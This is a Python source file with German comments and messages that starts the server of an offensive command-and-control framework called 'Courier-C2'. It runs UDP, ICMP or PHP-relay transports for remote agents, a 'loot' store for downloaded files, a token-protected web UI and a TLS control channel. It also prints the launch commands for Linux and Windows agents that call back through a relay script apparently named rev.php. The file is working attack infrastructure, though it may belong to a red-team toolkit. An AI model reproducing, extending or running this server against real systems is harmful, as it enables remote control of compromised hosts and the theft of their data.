"""Startet den C2: Transport, Hub, Web-UI und Terminal-Kontrollkanal."""
import argparse
import asyncio
import os
import secrets
import subprocess

import ssl
import sys

from aiohttp import web

from .control import ControlServer
from .hub import Hub, IcmpTransport, UdpTransport
from .php import PhpTransport
from .web import make_app

CERT_DIR = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(
    os.path.abspath(__file__)))), "data")


def ensure_cert(cert, key):
    """Selbstsigniertes Zertifikat erzeugen, falls keins angegeben ist."""
    if cert and key:
        return cert, key
    os.makedirs(CERT_DIR, exist_ok=True)
    cert = os.path.join(CERT_DIR, "control.pem")
    key = os.path.join(CERT_DIR, "control.key")
    if not (os.path.isfile(cert) and os.path.isfile(key)):
        try:
            subprocess.run([
                "openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                "-days", "825", "-subj", "/CN=courier-c2",
                "-keyout", key, "-out", cert], check=True,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            os.chmod(key, 0o600)
        except (OSError, subprocess.CalledProcessError) as exc:
            print(f"[c2] Zertifikat fehlgeschlagen ({exc}) - Kontrollkanal ohne TLS")
            return None, None
    return cert, key


def control_ssl(cert, key):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    return ctx


def main():
    ap = argparse.ArgumentParser(description="Courier-C2 (Web-UI + Terminal-Kanal)")
    ap.add_argument("--transport", choices=("udp", "icmp", "php"), default="udp")
    ap.add_argument("--port", type=int, default=8443, help="Agent-Port (UDP)")
    ap.add_argument("--bind", default="0.0.0.0", help="Bind-Adresse fuer Agenten")
    ap.add_argument("--ui", type=int, default=8787, help="Web-UI-Port")
    ap.add_argument("--ui-bind", default="127.0.0.1", help="Bind-Adresse der UI")
    ap.add_argument("--control-port", type=int, default=8788, help="CLI-Kanal-Port (0=aus)")
    ap.add_argument("--control-bind", default="127.0.0.1", help="Bind-Adresse des CLI-Kanals")
    ap.add_argument("--control-cert", default=None)
    ap.add_argument("--control-key", default=None)
    ap.add_argument("--no-tls", action="store_true", help="CLI-Kanal ohne TLS")
    ap.add_argument("--loot", default="loot", help="Ablage fuer Downloads")
    ap.add_argument("--token", default=None, help="Token fuer UI und CLI (sonst zufaellig)")
    ap.add_argument("--php-url", default=None, help="Proxy-URL, z. B. http://<host>/rev/rev.php")
    ap.add_argument("--php-key", default=None, help="Mailbox-Key (sonst zufaellig)")
    args = ap.parse_args()

    token = args.token or secrets.token_urlsafe(18)

    php_key = None
    hub = Hub(loot=args.loot)
    if args.transport == "icmp":
        hub.t = IcmpTransport(hub)
    elif args.transport == "php":
        if not args.php_url:
            ap.error("--php-url fehlt (z. B. http://host/rev/rev.php)")
        php_key = args.php_key or secrets.token_hex(16)
        hub.t = PhpTransport(hub, args.php_url, php_key)
    else:
        hub.t = UdpTransport(hub, args.port, args.bind)

    ctl_ctx = None
    cert = key = None
    if args.control_port and not args.no_tls:
        cert, key = ensure_cert(args.control_cert, args.control_key)
        if cert:
            ctl_ctx = control_ssl(cert, key)

    async def run():
        await hub.start()
        app = make_app(hub, token)
        runner = web.AppRunner(app)
        await runner.setup()
        await web.TCPSite(runner, args.ui_bind, args.ui).start()

        control = None
        if args.control_port:
            control = ControlServer(hub, token, args.control_bind,
                                    args.control_port, ctl_ctx, args.loot)
            await control.start()

        print(f"[c2] Transport {args.transport}"
              + (f" auf {args.bind}:{hub.t.port}" if args.transport == "udp"
                 else (f" via {args.php_url}" if args.transport == "php" else " (ICMP)")))
        print(f"[c2] UI : http://{args.ui_bind}:{args.ui}/?token={token}")
        if control:
            scheme = "tls" if ctl_ctx else "ohne TLS"
            print(f"[c2] CLI: python3 -m payloads.c2.cli --host {args.control_bind} "
                  f"--port {control.port} --token {token}")
            print(f"[c2] CLI-Kanal: {args.control_bind}:{control.port} ({scheme})"
                  + (f" - CA: {cert}" if cert else ""))
        if args.transport == "php":
            print(f"[c2] Agent: ./crl -w {args.php_url} {php_key}")
            print(f"[c2]       cr.exe -w {args.php_url} {php_key}")
        print("[c2] Strg-C beendet.")
        try:
            await asyncio.Event().wait()
        finally:
            if control:
                await control.stop()
            await runner.cleanup()
            await hub.stop()

    try:
        asyncio.run(run())
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    sys.exit(main())
